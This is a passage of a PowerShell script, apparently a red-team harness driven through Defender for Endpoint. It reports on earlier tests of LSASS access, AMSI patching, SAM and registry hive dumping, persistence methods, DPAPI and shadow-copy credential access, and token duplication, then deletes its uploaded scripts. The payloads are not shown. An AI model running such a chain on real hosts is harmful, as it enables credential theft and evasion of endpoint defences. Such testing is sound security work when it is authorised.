$postAmsi = Run-AdvancedQuery -Label "POST_AMSI" -Query "DeviceEvents | where DeviceName has '$deviceName' | where ActionType == 'AntivirusDetection' | where Timestamp > ago(30m) | project Timestamp, ActionType, FileName, AdditionalFields | take 10"
$postRWX = Run-AdvancedQuery -Label "POST_RWX" -Query "DeviceEvents | where DeviceName has '$deviceName' | where ActionType == 'NtAllocateVirtualMemoryApiCall' | where Timestamp > ago(30m) | project Timestamp, InitiatingProcessFileName, AdditionalFields | take 10"
$postSummary = Run-AdvancedQuery -Label "POST_SUMMARY" -Query "DeviceEvents | where DeviceName has '$deviceName' | where Timestamp > ago(30m) | summarize count() by ActionType | order by count_ desc | take 20"

# Show delta
if ($postAmsi -and $postAmsi.Results) {
    Write-Host "  NEW AMSI DETECTIONS:" -ForegroundColor Red
    foreach ($r in $postAmsi.Results) {
        $af = "$($r.AdditionalFields)"
        if ($af.Length -gt 120) { $af = $af.Substring(0, 120) + "..." }
        Write-Host "    $($r.Timestamp) | $($r.FileName) | $af" -ForegroundColor Red
    }
}
if ($postSummary -and $postSummary.Results) {
    Write-Host "  POST EVENT SUMMARY:" -ForegroundColor Cyan
    foreach ($r in $postSummary.Results) {
        Write-Host "    $($r.ActionType): $($r.count_)" -ForegroundColor Cyan
    }
}

# ========================================================================
#  PHASE 4: RESULTS ANALYSIS
# ========================================================================
Write-Host "`n========== PHASE 4: DEEP RESULTS ANALYSIS ==========" -ForegroundColor Magenta

foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    Write-Host "`n--- $key ---" -ForegroundColor $(if ($r.Status -eq 'SUCCESS') { 'Green' } elseif ($r.Status -eq 'FAILED') { 'Red' } else { 'Yellow' })
    Write-Host "Status: $($r.Status)" -ForegroundColor $(if ($r.Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
    if ($r.ActionId) { Write-Host "ActionId: $($r.ActionId)" -ForegroundColor Gray }

    if ($r.Output) {
        $output = "$($r.Output)"

        # Deep analysis per test
        switch -Wildcard ($key) {
            "T1_LSASS" {
                # Extract PPL context
                if ($output -match "Self PPL: (.+)") { Write-Host "  SELF PPL: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "Parent PPL: (.+)") { Write-Host "  PARENT PPL: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "LSASS PPL: (.+)") { Write-Host "  LSASS PPL: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "LSASS open result: (.+)") {
                    $openRes = $Matches[1]
                    Write-Host "  LSASS OPEN: $openRes" -ForegroundColor $(if ($openRes -match "OK") { "Green" } else { "Red" })
                }
                if ($output -match "LSASS modules: (.+)") { Write-Host "  MODULES: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "OS: (.+)") { Write-Host "  OS: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "Sessions=(.+)") { Write-Host "  SESSIONS: $($Matches[1].Substring(0, [Math]::Min(200, $Matches[1].Length)))" -ForegroundColor Cyan }
            }
            "T2_AMSI" {
                if ($output -match "Result: (.+)") {
                    $amsiRes = $Matches[1]
                    Write-Host "  AMSI PATCH: $amsiRes" -ForegroundColor $(if ($amsiRes -match "PATCHED") { "Green" } elseif ($amsiRes -match "NOT_LOADED") { "Yellow" } else { "Red" })
                }
                if ($output -match "Test1.*: (.+)") { Write-Host "  POST-PATCH TEST1: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "Test2.*: (.+)") { Write-Host "  POST-PATCH TEST2: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "Test3.*: (.+)") { Write-Host "  POST-PATCH TEST3: $($Matches[1])" -ForegroundColor Cyan }
            }
            "T3_SAM" {
                if ($output -match "SeBackup=(\S+)") { Write-Host "  PRIVILEGES: SeBackup=$($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "LSA boot key parts: (.+)") { Write-Host "  BOOT KEY: $($Matches[1])" -ForegroundColor $(if ($Matches[1] -match "OK") { "Green" } else { "Red" }) }
                if ($output -match "SAM user access: (.+)") { Write-Host "  SAM ACCESS: $($Matches[1])" -ForegroundColor $(if ($Matches[1] -match "ACCESSIBLE") { "Green" } else { "Red" }) }
                if ($output -match "Security policy: (.+)") { Write-Host "  SECURITY: $($Matches[1])" -ForegroundColor Cyan }
                # Hive save results
                foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
                    if ($output -match "$hive : (\S+)") { Write-Host "  HIVE $hive : $($Matches[1])" -ForegroundColor $(if ($Matches[1] -eq "SUCCESS") { "Green" } else { "Red" }) }
                }
                # Users
                if ($output -match "User: (.+)") { Write-Host "  LOCAL USERS found" -ForegroundColor Cyan }
            }
            "T4_PERSIST" {
                $persistMethods = @("Registry", "MDE_DIR", "EventLog", "ENV", "ScheduledTask", "WMI", "Service")
                foreach ($pm in $persistMethods) {
                    if ($output -match "${pm}.*: (SUCCESS|OK|CREATED|WRITE)") {
                        Write-Host "  PERSIST $pm : OK" -ForegroundColor Green
                    } elseif ($output -match "${pm}.*: (FAILED|ERROR)") {
                        Write-Host "  PERSIST $pm : FAILED" -ForegroundColor Red
                    }
                }
            }
            "T5_MULTI" {
                if ($output -match "DPAPI credential files: (\d+)") { Write-Host "  DPAPI FILES: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "DPAPI master keys: (\d+)") { Write-Host "  DPAPI KEYS: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "VSS CREATE: (\S+)") { Write-Host "  VSS SHADOW: $($Matches[1])" -ForegroundColor $(if ($Matches[1] -eq "SUCCESS") { "Green" } else { "Yellow" }) }
                if ($output -match "SAM via VSS: (.+)") { Write-Host "  SAM VIA VSS: $($Matches[1])" -ForegroundColor Green }
                if ($output -match "TOKEN_ALL_ACCESS=(\S+)") { Write-Host "  TOKEN: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "DupToken=(\S+)") { Write-Host "  TOKEN DUP: $($Matches[1])" -ForegroundColor Cyan }
                if ($output -match "ExclusionPath: (.+)") { Write-Host "  DEFENDER EXCLUSIONS: $($Matches[1])" -ForegroundColor Yellow }
            }
            "T7_MULTIQUEUE" {
                if ($output -match "MULTI_CMD_1_OK") { Write-Host "  MULTI-CMD 1: OK" -ForegroundColor Green }
                if ($output -match "MULTI_CMD_2_OK") { Write-Host "  MULTI-CMD 2: OK" -ForegroundColor Green }
            }
        }

        # Print raw output (truncated)
        $lines = $output -split "`n"
        $lineCount = $lines.Count
        Write-Host "  Raw output ($lineCount lines):" -ForegroundColor Gray
        foreach ($line in ($lines | Select-Object -First 40)) {
            $trimmed = $line.TrimEnd()
            if ($trimmed.Length -gt 0) {
                if ($trimmed.Length -gt 200) { $trimmed = $trimmed.Substring(0, 200) + "..." }
                Write-Host "    $trimmed" -ForegroundColor Gray
            }
        }
        if ($lineCount -gt 40) { Write-Host "    ... ($($lineCount - 40) more lines)" -ForegroundColor DarkGray }
    }
}

# ========================================================================
#  PHASE 5: CLEANUP
# ========================================================================
Write-Host "`n========== PHASE 5: CLEANUP ==========" -ForegroundColor Magenta
foreach ($s in $scripts) {
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$($s.Name)" -Headers $authH -Method DELETE -ErrorAction SilentlyContinue
        Write-Host "  Deleted: $($s.Name)" -ForegroundColor Gray
    } catch { Write-Host "  Delete failed: $($s.Name)" -ForegroundColor Yellow }
    Start-Sleep -Seconds 2
}

# ========================================================================
#  SUMMARY
# ========================================================================
$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
Write-Host "`n================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 2 COMPLETE" -ForegroundColor Cyan
Write-Host "  Start: $startTs | End: $endTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

$successCount = ($results.Values | Where-Object { $_.Status -eq "SUCCESS" }).Count
$failCount = ($results.Values | Where-Object { $_.Status -eq "FAILED" }).Count
$totalCount = $results.Count
Write-Host "  Results: $successCount SUCCESS / $failCount FAILED / $totalCount TOTAL" -ForegroundColor $(if ($failCount -eq 0) { "Green" } else { "Yellow" })

foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    $icon = switch ($r.Status) { "SUCCESS" { "[+]" } "FAILED" { "[-]" } default { "[?]" } }
    $color = switch ($r.Status) { "SUCCESS" { "Green" } "FAILED" { "Red" } default { "Yellow" } }
    Write-Host "  $icon $key : $($r.Status)" -ForegroundColor $color
}
